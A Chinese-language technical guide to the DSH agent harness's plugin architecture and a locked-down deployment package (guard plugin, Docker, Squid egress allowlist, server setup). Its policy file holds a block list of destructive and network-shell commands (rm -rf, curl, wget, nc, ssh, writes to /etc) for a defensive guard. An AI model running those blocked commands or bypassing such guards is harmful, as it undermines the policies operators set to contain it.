| 内核 | 单体闭环，模型/工具/循环写死在核心 | Cordis 微内核，只管装卸插件和接线 |
| 怎么扩展 | 在预留生命周期点挂配置/脚本 | 换插件、改配置，内核每部件都是插槽 |
| 插件身份 | 一包资源：命令、技能、子代理、MCP、`hooks.json` | 一段代码（`apply(ctx)`），和官方功能平级 |
| 钩子怎么跑 | 起子进程，stdin/stdout JSON + 退出码 | 原生直接调函数、直接返回决策；shell 钩子是兼容桥 |
| 改一处影响 | 主要影响「这一个行为」 | 换一个服务提供方，一串能力整体搬家 |
| 装卸 | 装载时定，改配置多要重启 | 热装热卸，卸载自动回滚不留残留 |

### 8.2 三个相同场景的两边做法

**场景 1：拦下 `rm -rf`**

CC：`settings.json` 里写 `PreToolUse` + `matcher: "Bash"` + `if: "Bash(rm *)"`，指向脚本；脚本从 stdin 读 JSON，输出拒绝 JSON 或退出码 2。

DSH（原生）：普通插件直接挂事件、返回决策，没有子进程与序列化：

```ts
ctx.on('tools/pre-execute', async (exec, next) => {
  if (exec.name === 'bash' && isDangerous(exec.args.command)) {
    return { kind: 'deny', reason: '禁止删除生产目录' }
  }
  return next()
})
```

DSH 也可以照 CC 配 shell 钩子——那就是官方兼容桥和社区插件，专为旧配置迁移用。

**场景 2：把执行环境换成远程沙箱**

CC：靠权限规则和沙箱开关管住工具行为，工具本身不变。
DSH：拔掉 `ctx.shell` 上的本地 shell、插上沙箱 shell；`bash`、`PTY`、`LSP` 全经 `ctx.shell` 取执行能力，**一起搬进沙箱**，Consumer 一行不改。

**场景 3：加一个新能力（接工单系统）**

CC：加 MCP server，或写 skill / 自定义命令。
DSH：`ctx.tools.register(defineTool({...}))` 注册进 `ctx.tools`，自动进入系统提示词与同一条执行流水线（门禁、审批、超时、渲染一视同仁）。

### 8.3 为什么「中间人」只在 DSH 被强调

- **CC 里，你站在成品外面**：核心已经把模型、循环、工具装配好了，只在固定时间点朝外喊一声，你接住回一句话；不需要知道内部怎么接线。
- **DSH 里，你站在成品里面**：所谓「成品」本身就是插件拼出来的；必须有个统一接头，否则 A import B、B import C 又变回改不动的单体。Context 就是接头。

> 换个说法：**CC 给你的是钩子；DSH 给的是产生钩子的那套结构。**

### 8.4 生态与现状差异

CC 钩子生态更成熟：事件更多（还有 `PostToolBatch`、`MessageDisplay`、`FileChanged`、`Setup`、`ConfigChange` 等）、处理器类型更全（`command`/`http`/`mcp_tool`/`prompt`/`agent`），还能用 `updatedInput` 改写工具入参、`updatedToolOutput` 改写结果。DSH 官方桥只承接 `command` 子集、不改参数；要完整 CC 风格体验得靠社区插件，且 DSH 仍在快速迭代、有破坏性变更。

---

## 第九章 插件开发契约

**一句结论**：契约就是「插头规格 + 用电申报 + 广播规矩 + 拔插头规矩」——按插座形状做、先申报要用哪个插座、听广播守排队规则、卸下时自己不留尾巴。

### 9.1 插头规格：入口约定

| 要求 | 具体写法 |
|---|---|
| 唯一名字 | `export const name = 'my-plugin'`（组合里的 id，也是 patch 定位键） |
| 入口 | `export function apply(ctx, config)`；要给别人提供服务才用 `class extends Service` |
| 清单 | 写在 `package.json` 的 `dsh` 字段（如 `"dsh": {"bundle": {"patch": "./cordis.patch.yml"}}`），**没有 `dsh.plugin.json`** |
| 依赖包名 | 必须 `import from '@deepseek-ai/cordis'`、`'@deepseek-ai/schemastery'`，**别用裸名 `cordis`/`schemastery`**（loader 装载闭包只认 `@deepseek-ai/*`） |

### 9.2 用电申报：先声明，再取电

```ts
export const inject = ['tools']   // 类式用 static inject / @Inject
```

未申报就访问 `ctx.shell`、`ctx.tools`，上下文代理会**拒绝**（capability-based）；动态取用 `ctx.inject(['x'], cb)`。这条管的是「够不够得着服务」，**不等于权限**；能不能执行危险操作由审批与沙箱管。

### 9.3 广播规矩：事件契约

1. **只挂已有事件，不私改主循环**：加能力 → 注册到 `ctx.tools` 等服务；加策略 → 挂事件瀑布；记事实 → 写会话事件。真要改 `agent-loop`，须同步更新架构文档。
2. **瀑布必须调 `next()`**：漏调会短路整条链；要拦就返回约定决策，如 `{ kind: 'deny', reason: '...' }`。
3. **别混两套账本**：`tools/result`（复数）是即时通知，`tool/result`（单数）才落盘；自定义持久事件须先 `declare module` 扩充 `SessionEventMap`，下游监听 `session/event`。
4. 自定义 Cordis 事件随插件卸载自动清理。

### 9.4 拔插头规矩：可逆、不留痕

通过 `ctx` 注册的监听、工具、定时器卸载时**自动回收**；自己开的进程、网络连接、文件句柄交给 `ctx.effect()`：

```ts
ctx.effect(() => {
  const timer = setInterval(heartbeat, 5000)
  return () => clearInterval(timer)   // 卸载时逆序执行
})
```

类式服务：`constructor` 里 `super(ctx, 'myService')`，**初始化必须同步**。

### 9.5 配置契约

- 导出 **Schemastery `Config` schema 并带默认值**，别只导 TS interface（否则无校验无默认值）；`apply` 拿到校验后配置。
- 静态覆盖走 patch 层：**按 id 定位、`config` 整行替换不是深合并**，没写的字段走 schema 默认。
- 让最终用户在 Settings 里改，用 `ctx.settings.register(ns, schema)`，与 patch 互补。

### 9.6 能力契约

- 完整能力 = **插座定义 + 提供方 + 使用方**三角色齐备。
- 工具首选 `defineTool`：声明 `parameters`、`output.schema` + `render`，`execute` 返回值必须与 schema 一致；只有声明 `isConcurrencySafe` 才允许并行；取消是协作式的，要观察 `exec.signal`。
- 作用域：`agent.ctx` 可遮蔽全局工具，`restrict` 只管可见性，**不是安全边界**。

### 9.7 装载契约

patch 文件是顶层 YAML 数组，只有两种操作：`insert` 追加行、按 `id` 覆盖整行（改 `name`/`config`/`disabled` 等）；`name` 与目标行不符只 warn 跳过。应用顺序：`profile.bundles → profile 的 cordis.patch.yml → $DSH_HOME/cordis.patch.yml → --patch`。三种挂载：bundle `dsh plugin --profile web add "github:owner/repo#main"`、本地 `add link:/path`、patch 手动 `insert`（scratch 流要求**绝对路径**）。验证：`dsh web --dump-config | grep my-plugin`。

### 9.8 最小插件示例

```ts
import type { Context } from '@deepseek-ai/cordis'
import z from '@deepseek-ai/schemastery'

export const name = 'greeter'
export const inject = ['tools']
export const Config = z.object({ greeting: z.string().default('你好') })

export function apply(ctx: Context, config: { greeting: string }) {
  const dispose = ctx.tools.register({
    name: 'say_hi',
    description: '按配置问候',
    parameters: { to: { type: 'string', required: true } },
    output: { schema: { type: 'string' }, render: (_a, v) => [{ type: 'text', text: String(v) }] },
    async execute({ to }) {
      ctx.on('tools/pre-execute', async (exec, next) => next()) // 监听随 ctx 自动清理
      return `${config.greeting}, ${to}!`
    },
  })
  ctx.effect(() => () => dispose())
}
```

### 9.9 四个常见坑

| 坑 | 后果 / 解法 |
|---|---|
| 未声明 `inject` 就访问 `ctx.tools` | Proxy 拒绝，先申报 |
| 用裸名 `cordis` / `schemastery` | 解析失败，改 `@deepseek-ai/*` |
| patch 的 `name` 写错或把 `config` 当深合并 | 条目静默失效 / 配置不符预期 |
| 只导 `Config` interface 不导 schema | 无校验无默认值 |

---

## 第十章 不可绕过管控：禁止 / 只允许，且用户无法更改

### 10.1 前提判断：常规做法为何都不够

**一句结论**：只要用户能改本机 DSH 的配置，就不存在「用户改不了」的禁令；要做到不可绕过，必须把策略执行放到**用户写不到的地方**——只读部署 + 进程外隔离 + DSH 内的单调守卫，三层叠加，缺一层都能被绕开。

| 常见做法 | 为什么不满足「用户无法更改」 |
|---|---|
| `hooks.json` / `.dsh/hooks.local.json` | 用户可直接改删；且多数 hook 引擎默认 fail-open（脚本出错放行） |
| `settings.yaml` 的 `permission.defaultPreset`、`/permission`、`DSH_PERMISSION_MODE` | 用户能切到 `danger-full-access`，这一档**直接短路** `bash-sandbox`/`pwsh-sandbox`/`fs-sandbox` |
| 在自己 profile 的 `cordis.patch.yml` 挂插件 | 用户能在自己的 profile 里按 id 覆盖或禁用它 |
| `ctx.tools.restrict()` / `inject` | 前者只管工具**可见性**不是安全边界；后者只管「够不够得着服务」 |
| DSH 自带沙箱 | 官方明示：**只覆盖文件效应**，无网络/进程/syscall/凭据限制，与宿主共享内核和文件系统，项目**未经安全审计**；定位是「防意外越界」，不是「防恶意进程」 |

### 10.2 三道锁总览

```mermaid
flowchart TB
    U["用户请求"] --> L1["锁 1 · 配置面只读<br/>OS 权限 + root 持有 + 启动哈希校验"]
    L1 --> L2["锁 2 · 进程外隔离<br/>容器只读根 + internal 网络 + 代理白名单"]
    L2 --> L3["锁 3 · 单调守卫 ctx.tools.guard<br/>工具/命令级 allow / deny"]
    L3 --> R["执行结果 + 外部审计"]
    L1 -. "堵死改规则" .-> X1["改 settings / patch / 装插件均失败"]
    L2 -. "堵死越界执行" .-> X2["写只读区 / 外联任意域名均失败"]
    L3 -. "堵死策略覆盖" .-> X3["后续 waterfall 不可翻回 allow"]
```

### 10.3 锁 1：把配置面变只读（堵死「改规则」）

- DSH 以**专用受限账号或容器**运行；普通用户对 `$DSH_HOME`、profiles 目录、插件目录、`settings.yaml` **没有写权限**（OS ACL / 只读挂载）。
- 启动器固定 `DSH_HOME`、`DSH_PERMISSION_MODE`，不继承用户 shell 的环境变量；禁用 `dsh plugin add` 写路径与 `--patch` 覆盖层。
- 强制策略插件写在**机器级 patch** `$DSH_HOME/cordis.patch.yml`（应用顺序里优先于每个 profile），启动时做**配置哈希校验**，发现漂移就 fail-closed 拒绝启动。

### 10.4 锁 2：把执行搬进进程外隔离（真正拦得住的一层）

- 不让 DSH 直接操作用户桌面环境，而是跑在**容器 / microVM / 远程执行器**里。按官方口径，这不是给 `ctx.sandbox` 加后端，而是**整体替换 `ctx.shell`、`ctx.fs` 的 provider**（执行世界一起换）。
- 容器与防火墙层落实禁止/只允许：
  - 文件系统：只读根 + 仅挂载允许写入的目录；
  - 网络：默认禁出网 + 域名白名单（DSH 沙箱管不了网络）；
  - 进程：seccomp / AppArmor 限制 syscall；不挂载用户凭据，改用短期令牌。
- 这层在 DSH 进程之外，**即使 DSH 内配置被篡改也突破不了边界**。

### 10.5 锁 3：DSH 内用「单调守卫」做工具级细粒度策略

关键区别：`tools/pre-execute` 是**可重排策略层**（后面插件能覆盖前面），而 `ctx.tools.guard()` 是**单调最终拒绝**——一旦 deny，任何后续插件都不能翻回 allow，且守卫身份受保护、顺序不可重排。强制策略必须挂这里：

```ts
export const name = 'org-policy-guard'

export function apply(ctx: Context) {
  ctx.tools.guard((exec) => {
    // 黑名单：命中即拒绝；白名单：默认拒绝，仅清单内放行
    if (!isAllowed(exec.name, exec.arguments)) {
      return 'Denied by organization policy'
    }
    return undefined   // 弃权，交还流水线
  })
}
```

语义示意：同步守卫，返回 reason 即拒绝；具体函数签名以所部署 DSH 版本源码为准。

配套三条：
- **审批设为 `never`，或不注册 answerer**——absent 时 fail-closed 视为拒绝，杜绝「用户点个允许就放行」；
- **严禁 `danger-full-access`**；沙箱模式固定 `read-only` 或 `workspace-write`；
- 用 `ctx.tools.restrict()` 把子 agent 可见工具也收窄（展示、查找、执行保持一致），但它只是辅助不是防线；`run_code`/PTC 的子调用同样走完整流水线并带父 token，所以守卫覆盖它们，但代码运行时本身按「等价 bash」的信任姿态评估，建议直接禁用 PTC 模式（部署包中固定 `DSH_TOOLS_MODE: native`）。

### 10.6 可选锁 4：外部审计与漂移告警

监听 `tools/result` 与 `session/event`，把拒绝记录、审批、沙箱模式变更转发到用户无权删除的集中日志；任何改配置、装插件的尝试直接告警。

### 10.7 需求落点表

| 要管什么 | 落点 |
|---|---|
| 禁止/只允许某工具、某类命令参数 | 锁 3 单调守卫 |
| 文件读写范围 | 锁 2 容器挂载 + DSH `read-only`/`workspace-write` |
| 网络外联、syscall | 锁 2（DSH 沙箱覆盖不到） |
| 防止切到全权限、改 hooks、装插件 | 锁 1 只读部署 + 启动校验 |
| 防止绕过容器本身 | 用户对宿主机无写/管理权限 |

### 10.8 诚实边界

如果用户拥有**宿主机的管理员权限**或物理控制权，任何软件层方案都挡不住他改文件、重启进程或直接跑命令。「用户无法更改」的前提是**把用户与 DSH 运行时做操作系统级隔离**（托管运行、用户只拿远程 Web/ACP 会话）；叠加官方「未经安全审计」的现状，别把任何单层当隔离保证。

---

## 第十一章 具体可操作部署包 `dsh-locked/`

> 口径：以下为对话中实际产出的部署包内容与操作步骤，属**基于公开文档查证与机制推演的工程方案，未在本机实测运行**；脚本语法已做静态校验（`bash -n`、`node --check`、PowerShell Parser）。

### 11.1 绕路方式与三层对应关系

| 绕路方式 | 只配 hook/权限预设为什么挡不住 | 对应哪道锁 |
|---|---|---|
| 改 `~/.dsh/settings.yaml` 或 `/permission` 切 `danger-full-access` | 用户有写权限；该档直接短路 DSH 沙箱 | 锁 1：配置只读 |
| 在 profile 里覆盖 patch、禁掉守卫插件、装自己的 hook 插件 | profile 归用户可写 | 锁 1：root 持有配置 + 启动哈希校验 |
| 读写允许目录外的文件、外联任意域名 | DSH 沙箱只覆盖文件效应，无网络/syscall 限制，共享内核 | 锁 2：容器只读根 + internal 网络 + 代理白名单 |
| 换工具、用 `run_code`/子 agent 绕道 | `tools/pre-execute` 可重排，后面插件可覆盖 | 锁 3：`ctx.tools.guard()` 单调守卫 |

### 11.2 文件清单

| 文件 | 作用 |
|---|---|
| `policy/guard.mjs` | 单调守卫插件，按规则拒绝工具与命令 |
| `policy/policy.json` | 白名单/黑名单与命令正则规则（构建期改，运行时改不了） |
| `policy/cordis.patch.yml` | 机器级 patch，装载守卫插件 |
| `policy/settings.yaml` | 固定 `permission.defaultPreset: workspace-write` |
| `Dockerfile` | 锁版本 `@deepseek-ai/dsh@0.4.0-rc.2`、非 root、只读层、启动哈希清单 |
| `entrypoint.sh` | 启动时校验 `manifest.sha256`，不通过就拒绝启动 |
| `compose.yaml` | 只读根 + internal 网络 + 端口只绑 `127.0.0.1:3080` + 固定 `DSH_PERMISSION_MODE`/`DSH_TOOLS_MODE=native` |
| `egress/Dockerfile`、`egress/squid.conf` | Squid 出站白名单（仅 `.deepseek.com`） |
| `verify.ps1` | 一键验收脚本 |
| `deploy/server-setup.sh` 等 | 远端托管初始化（见第十二章） |

### 11.3 核心代码

**`policy/guard.mjs`**（单调守卫插件，完整实现）：

```js
import { readFileSync, realpathSync, existsSync } from 'node:fs'
import { dirname, resolve, sep } from 'node:path'

export const name = 'org-policy-guard'
export const inject = ['tools']

const rules = JSON.parse(readFileSync('/opt/dsh/policy/policy.json', 'utf8'))
const allowTools = new Set(rules.allowTools || [])
const denyTools = new Set(rules.denyTools || [])
const writeTools = new Set(rules.writeTools || [])
const allowCommands = (rules.allowCommands || []).map(s => new RegExp(s))
const denyCommands = (rules.denyCommands || []).map(s => new RegExp(s))
const writableRoots = (rules.writableRoots || []).map(p => resolve(p))

function canonical(path) {
  if (typeof path !== 'string' || !path) return null
  const abs = resolve(path)
  let cur = abs
  const tail = []
  while (!existsSync(cur)) {
    tail.unshift(cur.split(sep).pop())
    const parent = dirname(cur)
    if (parent === cur) break
    cur = parent
  }
  try {
    return resolve(realpathSync(cur), ...tail)
  } catch {
    return abs
  }
}

function insideWritableRoot(path) {
  const c = canonical(path)
  if (!c) return false
  return writableRoots.some(root => c === root || c.startsWith(root + sep))
}

function checkCommand(cmd) {
  if (typeof cmd !== 'string') return 'command field is missing'
  const normalized = cmd.replace(/\s+/g, ' ').trim()
  for (const re of denyCommands) {
    if (re.test(normalized)) return 'matches a deny pattern'
  }
  if (rules.mode === 'allowlist' && allowCommands.length > 0) {
    if (!allowCommands.some(re => re.test(normalized))) {
      return 'does not match any allow pattern'
    }
  }
  return null
}

export function apply(ctx) {
  // Monotonic guard: a denial cannot be overridden by any later waterfall listener.
  ctx.tools.guard((exec) => {
    const toolName = String(exec.name || '')
    const args = exec.arguments || {}

    if (denyTools.has(toolName)) {
      return `Tool "${toolName}" is denied by organization policy.`
    }
    if (rules.mode === 'allowlist' && !allowTools.has(toolName)) {
      return `Tool "${toolName}" is not in the organization allowlist.`
    }
    if (toolName === 'bash' || toolName === 'pwsh' || toolName === 'shell') {
      const reason = checkCommand(args.command)
      if (reason) return `Command denied (${reason}).`
    }
    if (writeTools.has(toolName) && typeof args.path === 'string' && args.path) {
      if (!insideWritableRoot(args.path)) {
        return `Write target "${args.path}" is outside the writable root.`
      }
    }
    return undefined
  })
}
```

**`policy/policy.json`**（当前为最严格白名单示例）：

```json
{
  "mode": "allowlist",
  "allowTools": ["read", "grep", "glob", "list_dir", "bash", "todo_write"],
  "denyTools": ["run_code", "subagent", "cua", "web_fetch", "web_search"],
  "writeTools": ["write", "edit", "str_replace_editor"],
  "allowCommands": [
    "^(git status|git diff|git log|npm test|pnpm test|pnpm build)(\\s|$)"
  ],
  "denyCommands": [
    "\\brm\\s+-[A-Za-z]*[rf]",
    "\\b(sudo|su|chmod|chown|ssh|scp|curl|wget|nc|ncat)\\b",
    ">\\s*/?(etc|root|var/lib)"
  ],
  "writableRoots": ["/workspace"]
}
```

**`policy/cordis.patch.yml`** 与 **`policy/settings.yaml`**、**`entrypoint.sh`**：

```yaml
- insert:
    - id: org-policy-guard
      name: '/opt/dsh/policy/guard.mjs'
```

```yaml
permission:
  defaultPreset: workspace-write
```

```sh
#!/bin/sh
set -eu
cd /opt/dsh/policy
sha256sum -c manifest.sha256
exec su -s /bin/sh dshuser -c 'exec dsh web'
```

**`Dockerfile`**：

```dockerfile
FROM node:24-bookworm-slim

ENV DSH_HOME=/opt/dsh-home \
    DSH_PERMISSION_MODE=workspace-write \
    NODE_ENV=production

RUN apt-get update && apt-get install -y --no-install-recommends \
      ca-certificates curl gosu coreutils tini \
    && rm -rf /var/lib/apt/lists/*

RUN npm install -g @deepseek-ai/dsh@0.4.0-rc.2 && npm cache clean --force

RUN useradd -u 10001 -m -s /bin/sh dshuser \
    && mkdir -p /opt/dsh-home /var/lib/dsh-data/sessions /var/lib/dsh-data/logs /var/lib/dsh-data/state \
    && ln -s /var/lib/dsh-data/sessions /opt/dsh-home/sessions \
    && ln -s /var/lib/dsh-data/logs /opt/dsh-home/logs \
    && ln -s /var/lib/dsh-data/state /opt/dsh-home/state \
    && chown -R dshuser:dshuser /var/lib/dsh-data

COPY policy/ /opt/dsh/policy/
COPY entrypoint.sh /usr/local/bin/entrypoint.sh

RUN chmod +x /usr/local/bin/entrypoint.sh \
    && cd /opt/dsh/policy \
    && sha256sum guard.mjs policy.json cordis.patch.yml settings.yaml > manifest.sha256 \
    && cp /opt/dsh/policy/cordis.patch.yml /opt/dsh-home/cordis.patch.yml \
    && cp /opt/dsh/policy/settings.yaml /opt/dsh-home/settings.yaml \
    && chmod 0444 /opt/dsh/policy/* /opt/dsh-home/cordis.patch.yml /opt/dsh-home/settings.yaml

VOLUME ["/var/lib/dsh-data"]
EXPOSE 3080
ENTRYPOINT ["/usr/bin/tini", "--", "/usr/local/bin/entrypoint.sh"]
```

**`compose.yaml`**（含第十二章受控文件交换调整）：

```yaml
services:
  dsh:
    build: .
    image: dsh-locked:local
    read_only: true
    tmpfs:
      - /tmp:rw,noexec,nosuid,size=256m
    cap_drop:
      - ALL
    security_opt:
      - no-new-privileges:true
    pids_limit: 256
    mem_limit: 2g
    environment:
      DSH_HOME: /opt/dsh-home
      DSH_PERMISSION_MODE: workspace-write
      DSH_TOOLS_MODE: native
      DEEPSEEK_API_KEY: ${DEEPSEEK_API_KEY:?set DEEPSEEK_API_KEY before running compose}
      HTTPS_PROXY: http://egress:3128
      HTTP_PROXY: http://egress:3128
      NO_PROXY: 127.0.0.1,localhost
    volumes:
      - ./inbox:/workspace/inbox:ro
      - ./outbox:/workspace/outbox:rw
      - dsh-data:/var/lib/dsh-data:rw
    ports:
      - "127.0.0.1:3080:3080"
    depends_on:
      - egress
    networks:
      - dsh-internal
    restart: unless-stopped

  egress:
    build: ./egress
    image: dsh-egress:local
    networks:
      - dsh-internal
      - egress-out
    restart: unless-stopped

networks:
  dsh-internal:
    internal: true
  egress-out: {}

volumes:
  dsh-data:
```

**`egress/Dockerfile`** 与 **`egress/squid.conf`**：

```dockerfile
FROM alpine:3.21
RUN apk add --no-cache squid
COPY squid.conf /etc/squid/squid.conf
EXPOSE 3128
```

```
visible_hostname egress
http_port 3128
acl SSL_ports port 443
acl localnet src 172.16.0.0/12
acl localnet src 10.0.0.0/8
acl localnet src 192.168.0.0/16
acl allowed_sites dstdomain .deepseek.com
http_access deny !SSL_ports
http_access allow localnet allowed_sites
http_access deny all
cache deny all
access_log stdio:/dev/stdout
dns_v4_first on
```

### 11.4 本地部署操作步骤

```powershell
cd C:\Users\HUAWEI\WorkBuddy\2026-12-31-08-17-59\dsh-locked

# 1. 先查实际工具名（按真实名字调整 policy.json 再构建）
$env:DEEPSEEK_API_KEY = "你的 DeepSeek API Key"
docker compose build
docker compose up -d
docker compose exec -T dsh /usr/local/bin/dsh web --dump-config

# 2. 按 dump 出来的工具名改 policy.json 的 allowTools / denyTools，然后重建生效
docker compose down
docker compose build
docker compose up -d

# 3. 验收
.\verify.ps1
```

浏览器打开 `http://127.0.0.1:3080` 使用；API Key 只以环境变量注入容器，不落盘、不进镜像；`$DSH_HOME` 里的 `.env`/`.credentials.yaml` 也在只读层，用户读不到。

### 11.5 验收清单

| 尝试动作 | 预期结果 | 拦截层 |
|---|---|---|
| 让模型跑 `rm -rf` / `curl` | 守卫拒绝 + 只读根 | 锁 3 + 锁 2 |
| 写 `/etc` 或 workspace 外 | 守卫拒绝 + 挂载只读 | 锁 3 + 锁 2 |
| UI 里改 Settings 为 `danger-full-access` | 保存失败（`settings.yaml` 0444） | 锁 1 |
| 用 `/permission` 切档 | 写不进；`DSH_PERMISSION_MODE` 进程级固定 | 锁 1 |
| 装插件 / 改 `cordis.patch.yml` | 无写权限；篡改后启动哈希校验失败 | 锁 1 |
| 模型外联任意域名 | Squid 403，仅 `api.deepseek.com` 可达 | 锁 2 |
| 借 `run_code` 或子 agent 绕道 | `denyTools` 命中；子调用同走守卫且带父 token | 锁 3 |

`verify.ps1` 覆盖只读配置、只读根、outbox 可写/inbox 只读、非白名单网络阻断、白名单端点可达等自动化检查；其余在 Web UI 手工点一遍。

### 11.6 规则调整方式

- 改成「**只禁止几件事**」：`"mode"` 改 `"denylist"`、清空 `"allowCommands"`，在 `denyTools` / `denyCommands` 列禁令；
- 保持「**只允许几件事**」：`"mode": "allowlist"`，按 `dsh web --dump-config` 的真实工具名填 `allowTools` / `allowCommands`；
- **改完必须 `docker compose build && up -d` 重建**，因为策略在只读镜像层——这本身也是「用户运行时改不了」的一部分。

---

## 第十二章 防篡改落位：把部署包放到用户碰不到的地方

### 12.1 一句话结论

**同机改 NTFS/目录权限只能「防君子」；真正让用户改不了，得把 `dsh-locked/` 放到用户没有登录权限的服务器上，用户只拿一个带认证的 HTTPS 浏览器入口。**

### 12.2 路径 B（推荐）：远端托管

```mermaid
flowchart LR
    U["用户浏览器<br/>HTTPS + 认证"] --> C["Caddy<br/>TLS / Basic Auth / 反代"]
    C --> D["dsh 容器<br/>internal 网络 · 只读根"]
    D --> E["egress 代理<br/>仅 api.deepseek.com:443"]
    subgraph HOST["服务器（用户无 SSH、不在 docker 组、无 sudo）"]
        C
        D
        E
    end
    F["/opt/dsh-locked · root:root 0750<br/>/etc/dsh-locked/api.env · 0600"] -. "仅部署方可写" .-> D
```

部署步骤（在用户碰不到的 Linux 服务器上，以部署方 root 执行）：

```bash
# 1. 生成 Web 登录密码哈希，替换 deploy/Caddyfile 里的占位串
sudo apt install -y caddy
caddy hash-password --plaintext '强密码'

# 2. 把整个 dsh-locked/ 传到服务器任意目录，然后执行初始化
export DEEPSEEK_API_KEY='sk-...'
sudo bash deploy/server-setup.sh
```

**权限矩阵**

| 对象 | 读 | 写 | 用户能否触碰 |
|---|---|---|---|
| `/opt/dsh-locked`（compose、Dockerfile、policy、entrypoint） | root | root | 否，无 SSH |
| `/etc/dsh-locked/api.env`（API Key） | root | root | 否 |
| Docker socket | root / docker 组 | 同左 | **否，绝不把用户加进 docker 组** |
| `inbox/` → 容器 `/workspace/inbox` | 容器内 + 部署方 | 受控上传通道 | 只经部署方给的上传入口放输入 |
| `outbox/` → 容器 `/workspace/outbox` | 用户 + 容器内 | 仅容器内 | 只读取结果 |
| HTTPS Web UI | 通过认证的用户 | 会话内操作 | **是，唯一入口** |

> 最容易漏的一条：即使 `/opt/dsh-locked` 锁成 root，`/var/run/docker.sock` 若对用户可读，他照样能 `docker compose` 改容器。所以服务器必须是**用户连登录都登录不上**，或至少不在 docker 组。

### 12.3 服务端初始化脚本

**`deploy/server-setup.sh`**：

```bash
#!/usr/bin/env bash
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
BUNDLE_SRC="$(cd "$SCRIPT_DIR/.." && pwd)"
TARGET=/opt/dsh-locked

apt-get update
apt-get install -y ca-certificates curl gnupg caddy
install -m 0755 -d /etc/apt/keyrings
curl -fsSL https://download.docker.com/linux/ubuntu/gpg -o /etc/apt/keyrings/docker.asc
chmod a+r /etc/apt/keyrings/docker.asc
echo "deb [arch=$(dpkg --print-architecture) signed-by=/etc/apt/keyrings/docker.asc] https://download.docker.com/linux/ubuntu $(. /etc/os-release && echo "$VERSION_CODENAME") stable" > /etc/apt/sources.list.d/docker.list
apt-get update
apt-get install -y docker-ce docker-ce-cli containerd.io docker-buildx-plugin docker-compose-plugin

install -d -m 0750 -o root -g root "$TARGET"
cp -a "$BUNDLE_SRC/." "$TARGET/"
chown -R root:root "$TARGET"
chmod -R go-w "$TARGET"
chmod 0750 "$TARGET"
chmod 0444 "$TARGET"/policy/* "$TARGET"/entrypoint.sh "$TARGET"/Dockerfile "$TARGET"/compose.yaml

install -d -m 0700 -o root -g root /etc/dsh-locked
printf 'DEEPSEEK_API_KEY=%s\n' "${DEEPSEEK_API_KEY:?set DEEPSEEK_API_KEY in the deploy shell}" > /etc/dsh-locked/api.env
chmod 0600 /etc/dsh-locked/api.env

install -m 0644 "$SCRIPT_DIR/dsh-locked.service" /etc/systemd/system/dsh-locked.service
install -m 0644 "$SCRIPT_DIR/Caddyfile" /etc/caddy/Caddyfile
systemctl daemon-reload
systemctl enable --now dsh-locked
systemctl reload caddy
```

**`deploy/dsh-locked.service`**：

```ini
[Unit]
Description=Locked DeepSeek Harness deployment
After=docker.service network-online.target
Requires=docker.service

[Service]
Type=simple
WorkingDirectory=/opt/dsh-locked
ExecStart=/bin/sh -c 'set -a; . /etc/dsh-locked/api.env; set +a; docker compose up -d; docker compose logs -f'
ExecStop=/bin/sh -c 'docker compose down'
Restart=on-failure
RestartSec=10

[Install]
WantedBy=multi-user.target
```

**`deploy/Caddyfile`**：

```
dsh.corp.example {
	basic_auth {
		deploy REPLACE_WITH_CADDY_HASH_PASSWORD_OUTPUT
	}
	reverse_proxy 127.0.0.1:3080
	header {
		Strict-Transport-Security "max-age=31536000"
		X-Content-Type-Options "nosniff"
		Referrer-Policy "no-referrer"
	}
}
```

### 12.4 受控文件交换

用户不进服务器，所以把原来单一 `./workspace` 拆成 `inbox`（`:ro` 只读挂载）与 `outbox`（`:rw` 可写挂载）：输入经部署方提供的受控通道（SFTP / 对象存储 / 工单上传）落进 `inbox`，结果由 `outbox` 单向同步给用户只读。符合数据合规要求，也与派生型文档链的输入输出模式一致。

### 12.5 路径 A（同机 Windows）：缓解而非根治

`deploy/windows-isolate.ps1`：建非管理员服务账号 `dshsvc`，用 `icacls /inheritance:r` 去掉 `Users` 继承、只给 `SYSTEM`/`Administrators`/`dshsvc` 权限，并以 `dshsvc` 注册计划任务拉起 compose。

```powershell
.\deploy\windows-isolate.ps1 -Bundle 'C:\dsh-locked' -EndUser '普通用户名'
```

脚本先检查目标用户**不在 Administrators 组**，否则直接报错退出——管理员能随时夺取文件所有权，ACL 对他无效。更根本的限制：**Docker Desktop 跑在交互用户会话里**，普通用户仍能停掉 Docker、重置引擎或改 Docker Desktop 设置。所以同机方案只是提高改动成本，达不到「用户无法更改」；要硬边界只能走路径 B。

### 12.6 本轮对部署包的改动

- 更新 `compose.yaml`：`./workspace` 拆为 `./inbox:/workspace/inbox:ro` + `./outbox:/workspace/outbox:rw`
- 更新 `verify.ps1`：第 5 项改为验证 outbox 可写、inbox 只读
- 新增 `inbox/`、`outbox/`、`deploy/server-setup.sh`、`deploy/dsh-locked.service`、`deploy/Caddyfile`、`deploy/windows-isolate.ps1`（脚本语法已静态校验通过）

> 一句话收尾：**「用户改不了」不是文件权限问题，是「用户接触不到运行时」问题——把部署包锁在 root 手里、把用户挡在浏览器里，前面三层锁才真正成立。**

---

## 第十三章 profile 是什么

### 13.1 专业口径：接线图

**一句结论**：profile 就是一份**「这面墙上插哪些电器、怎么接线」的命名清单**。同一个 DSH 内核（墙）不变，换一份 profile，就拼出不同形态的产品。

| 概念 | 人话 |
|---|---|
| Cordis 内核 | 墙 + 插座规格 |
| 插件 | 单个电器 |
| **bundle** | 一捆预接好线的成套电器（「基础能力包」「Web 界面包」） |
| **profile** | 一份清单：这回要用哪几捆 bundle，再在哪些行上改参数 |
| **patch** | 清单上的手写批注：插一行、改一行的配置 |

### 13.2 目录结构与五层叠加

```
$DSH_HOME/profiles/web/
├── package.json          # dsh.profile.bundles：列出要用哪些 bundle
├── cordis.patch.yml      # 这份 profile 自己的批注（覆盖行）
└── node_modules/         # 装好的插件包
```

反直觉细节：**根 `cordis.yml` 每次启动都会被重写成空的 `[]`**。真实插件装配树 **100% 由各层 patch 拼出来**——profile 不是「最终配置」，而是一组「按什么顺序往空墙上插东西」的指令。

| 顺序 | 层 | 谁写的 | 作用 |
|---|---|---|---|
| 1 | `profile.bundles` | 部署包 | 先铺进 bundled 自带的所有行（含 win32 平台门控） |
| 2 | profile 自身 `cordis.patch.yml` | profile 管理者 | 增/改本 profile 的插件行与配置 |
| 3 | `$DSH_HOME/cordis.patch.yml` | **机器/部署方** | 越权于所有 profile，机器级统一强制 |
